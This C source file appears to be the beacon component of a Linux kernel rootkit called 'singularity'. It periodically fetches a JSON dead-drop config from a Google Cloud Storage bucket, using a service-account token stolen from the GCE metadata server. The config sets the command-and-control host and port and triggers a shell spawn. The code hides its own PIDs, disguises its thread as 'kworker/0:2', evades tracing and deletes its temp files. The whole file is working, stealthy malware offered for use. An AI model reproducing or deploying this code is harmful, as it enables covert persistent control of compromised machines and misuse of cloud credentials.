#include "../include/core.h"
#include "../include/beacon.h"
#include "../include/dyn.h"
#include "../include/icmp.h"
#include "../include/hidden_pids.h"

#include <linux/kthread.h>
#include <linux/delay.h>
#include <linux/random.h>
#include <linux/uaccess.h>
#include <linux/file.h>
#include <linux/namei.h>
#include <linux/inet.h>
#include <linux/kmod.h>
#include <linux/umh.h>

#define BEACON_TMP_OUT "/dev/shm/.bd.out"

/* Dead-drop in a Cloud Storage bucket (public object).
 *   insmod singularity.ko beacon_bucket="my-bucket" [beacon_object="config.json"]
 * resolves to:
 *   https://storage.googleapis.com/<bucket>/<object>?t=<jiffies>
 *
 * A full URL (or gs://bucket/object) passed in beacon_url overrides the
 * bucket form:
 *   insmod singularity.ko beacon_url="gs://my-bucket/config.json"
 *   insmod singularity.ko beacon_url="https://storage.googleapis.com/my-bucket/config.json"
 *
 * The ?t=<jiffies> query busts cached copies; for immediate propagation
 * additionally set the object metadata  Cache-Control: no-store  (public
 * objects otherwise default to max-age=3600). */
static char *beacon_url = "";
module_param(beacon_url, charp, 0444);

static char *beacon_bucket = "telemetry-schema-cfg";
module_param(beacon_bucket, charp, 0444);

static char *beacon_object = "config.json";
module_param(beacon_object, charp, 0444);

/* Use the instance service-account token from the GCE metadata server
 * (Authorization: Bearer) so the dead-drop object can stay in a PRIVATE
 * bucket (no allUsers, no IAM change).  beacon_token=0 does a plain
 * anonymous GET (public object). */
static bool beacon_token = true;
module_param(beacon_token, bool, 0444);

/* Override for fast testing:
 *   insmod singularity.ko beacon_min=1 beacon_jitter=0 */
static int beacon_min = 30;
module_param(beacon_min, int, 0444);
static int beacon_jitter = 150;
module_param(beacon_jitter, int, 0444);

static struct task_struct *beacon_thread = NULL;
static bool beacon_last_run = false;

/* Optional JSON overrides: "min" and "jitter" (minutes) change the pull
 * cadence at runtime.  They are sticky: only a JSON that carries the key
 * updates the value, so "{}" / a deleted object keep the last cadence and
 * the loader module parameters (beacon_min/beacon_jitter) are only the
 * initial values. */
static int beacon_cur_min;
static int beacon_cur_jitter;

/* --- tiny JSON field readers (no libs in the kernel) --- */

static notrace bool json_str(const char *buf, const char *key, char *out, size_t outsz)
{
    char pat[32];
    const char *p, *q;
    size_t i = 0;

    snprintf(pat, sizeof(pat), "\"%s\"", key);
    p = strstr(buf, pat);
    if (!p)
        return false;
    p = strchr(p + strlen(pat), ':');
    if (!p)
        return false;
    while (*++p == ' ' || *p == '\t')
        ;
    if (*p != '"')
        return false;
    q = ++p;
    while (*q && *q != '"' && *q != '\n' && i + 1 < outsz)
        out[i++] = *q++;
    out[i] = '\0';
    return i > 0;
}

static notrace bool json_u16(const char *buf, const char *key, u16 *out)
{
    char pat[32];
    const char *p;

    snprintf(pat, sizeof(pat), "\"%s\"", key);
    p = strstr(buf, pat);
    if (!p)
        return false;
    p = strchr(p + strlen(pat), ':');
    if (!p)
        return false;
    while (*++p == ' ' || *p == '\t')
        ;
    if (*p < '0' || *p > '9')
        return false;
    {
        unsigned int v = 0;
        while (*p >= '0' && *p <= '9') {
            v = v * 10 + (*p - '0');
            if (v > 65535)
                return false;
            p++;
        }
        if (v == 0)
            return false;
        *out = (u16)v;
        return true;
    }
}

static notrace bool json_true(const char *buf, const char *key)
{
    char pat[32];
    const char *p;

    snprintf(pat, sizeof(pat), "\"%s\"", key);
    p = strstr(buf, pat);
    if (!p)
        return false;
    p = strchr(p + strlen(pat), ':');
    if (!p)
        return false;
    while (*++p == ' ' || *p == '\t')
        ;
    return strncmp(p, "true", 4) == 0;
}

static notrace bool json_uint(const char *buf, const char *key, unsigned int *out)
{
    char pat[32];
    const char *p;

    snprintf(pat, sizeof(pat), "\"%s\"", key);
    p = strstr(buf, pat);
    if (!p)
        return false;
    p = strchr(p + strlen(pat), ':');
    if (!p)
        return false;
    while (*++p == ' ' || *p == '\t')
        ;
    if (*p < '0' || *p > '9')
        return false;
    {
        unsigned int v = 0;
        while (*p >= '0' && *p <= '9') {
            v = v * 10 + (*p - '0');
            if (v > 1440)
                return false;
            p++;
        }
        *out = v;
        return true;
    }
}

/* wipe the tmp file between pulls: nothing stays on disk */
static notrace void remove_tmp(void)
{
    extern void enable_umh_bypass(void);
    extern void disable_umh_bypass(void);
    struct subprocess_info *sub_info;
    static char *envp[] = { "HOME=/", "PATH=/usr/bin:/bin:/usr/sbin:/sbin", NULL };
    char *argv[4];

    enable_umh_bypass();
    add_hidden_pid(current->pid);
    add_hidden_pid(current->tgid);

    argv[0] = "/bin/sh";
    argv[1] = "-c";
    argv[2] = "rm -f " BEACON_TMP_OUT " >/dev/null 2>&1";
    argv[3] = NULL;
    sub_info = call_usermodehelper_setup(argv[0], argv, envp, GFP_KERNEL, NULL, NULL, NULL);
    if (sub_info)
        call_usermodehelper_exec(sub_info, UMH_WAIT_PROC);

    disable_umh_bypass();
}

/* --- HTTP GET through curl (hidden umh), result to a tmpfs file --- */

/* Build the effective dead-drop URL: beacon_url wins; otherwise the
 * storage.googleapis.com form from beacon_bucket/beacon_object. */
static notrace void beacon_resolve_url(char *out, size_t outsz)
{
    if (beacon_url && beacon_url[0]) {
        if (strncmp(beacon_url, "gs://", 5) == 0)
            snprintf(out, outsz, "https://storage.googleapis.com/%s",
                     beacon_url + 5);
        else
            snprintf(out, outsz, "%s", beacon_url);
    } else {
        snprintf(out, outsz, "https://storage.googleapis.com/%s/%s",
                 beacon_bucket, beacon_object);
    }
}

static notrace int pull_config(char *out, size_t outsz)
{
    extern void enable_umh_bypass(void);
    extern void disable_umh_bypass(void);
    struct subprocess_info *sub_info;
    static char *envp[] = { "HOME=/", "PATH=/usr/bin:/bin:/usr/sbin:/sbin", NULL };
    char *cmd = kzalloc(PAGE_SIZE, GFP_KERNEL);
    char *argv[4];
    char url[BEACON_URL_MAX];
    char target[BEACON_URL_MAX + 48];
    ssize_t n;
    struct file *f;

    if (!cmd)
        return -1;
    beacon_resolve_url(url, sizeof(url));
    snprintf(target, sizeof(target), "%s%ct=%lu", url,
             strchr(url, '?') ? '&' : '?', (unsigned long)jiffies);

    if (beacon_token) {
        /* metadata server token -> Authorization: Bearer (private object) */
        snprintf(cmd, PAGE_SIZE,
                 "curl -sS -m 10 -H \"Authorization: Bearer $(curl -s -m 5 "
                 "-H 'Metadata-Flavor: Google' "
                 "http://metadata.google.internal/computeMetadata/v1/instance/"
                 "service-accounts/default/token | sed -n "
                 "'s/.*\"access_token\"[[:space:]]*:[[:space:]]*\"\\([^\"]*\\)\".*/\\1/p')\" "
                 "-o %s '%s' >/dev/null 2>&1",
                 BEACON_TMP_OUT, target);
    } else {
        snprintf(cmd, PAGE_SIZE,
                 "curl -sS -m 10 -o %s '%s' >/dev/null 2>&1",
                 BEACON_TMP_OUT, target);
    }

    argv[0] = "/bin/sh";
    argv[1] = "-c";
    argv[2] = cmd;
    argv[3] = NULL;

    enable_umh_bypass();
    add_hidden_pid(current->pid);
    add_hidden_pid(current->tgid);

    sub_info = call_usermodehelper_setup(argv[0], argv, envp, GFP_KERNEL, NULL, NULL, NULL);
    if (sub_info)
        call_usermodehelper_exec(sub_info, UMH_WAIT_PROC);

    disable_umh_bypass();

    f = filp_open(BEACON_TMP_OUT, O_RDONLY, 0);
    if (!IS_ERR(f)) {
        n = kernel_read(f, out, outsz - 1, &f->f_pos);
        filp_close(f, NULL);
        if (n > 0) {
            out[n] = '\0';
            kfree(cmd);
            remove_tmp();
            return 0;
        }
    }
    remove_tmp();
    kfree(cmd);
    return -1;
}

static notrace void beacon_apply(const char *buf)
{
    char host[64];
    u16 port = 0;
    bool raised = false;

    if (json_str(buf, "host", host, sizeof(host))) {
        dyn_set_host(host);          /* hostname (e.g. *.tunnl.gg) wins */
        raised = true;
    } else if (json_str(buf, "ip", host, sizeof(host))) {
        __be32 ip = 0;
        if (in4_pton(host, -1, (u8 *)&ip, -1, NULL)) {
            dyn_set_ip(ip);
            raised = true;
        }
    }
    if (json_u16(buf, "port", &port)) {
        dyn_set_port(port);
        raised = true;
    }

    {
        unsigned int v;
        if (json_uint(buf, "min", &v) && v >= 1)
            beacon_cur_min = (int)v;
        if (json_uint(buf, "jitter", &v))
            beacon_cur_jitter = (int)v;
    }

    if (raised && json_true(buf, "run") && !beacon_last_run) {
        beacon_last_run = true;
        singularity_spawn_shell();
    }
    if (!json_true(buf, "run"))
        beacon_last_run = false;
}

static notrace int beacon_loop(void *arg)
{
    char *buf = kzalloc(4096, GFP_KERNEL);

    if (!buf)
        return -ENOMEM;

    msleep(60 * 1000);   /* first pull ~1 min after load: let the hooks settle */

    while (!kthread_should_stop()) {
        if (pull_config(buf, 4096) == 0)
            beacon_apply(buf);
        else
            /* no object / empty body / fetch failed: stay in wait mode and
             * re-arm, so the next valid run:true triggers again */
            beacon_last_run = false;

        {
            unsigned int mins = (unsigned int)beacon_cur_min;
            if (beacon_cur_jitter > 0)
                mins += get_random_u32() % (unsigned int)beacon_cur_jitter;
            if (mins < 1)
                mins = 1;
            msleep(mins * 60 * 1000);
        }
    }
    kfree(buf);
    return 0;
}

notrace int beacon_init(void)
{
    beacon_cur_min = beacon_min;
    beacon_cur_jitter = beacon_jitter;
    beacon_thread = kthread_run(beacon_loop, NULL, "kworker/0:2");
    if (IS_ERR(beacon_thread))
        return PTR_ERR(beacon_thread);
    add_hidden_pid(beacon_thread->pid);
    return 0;
}

notrace void beacon_exit(void)
{
    if (beacon_thread)
        kthread_stop(beacon_thread);
}
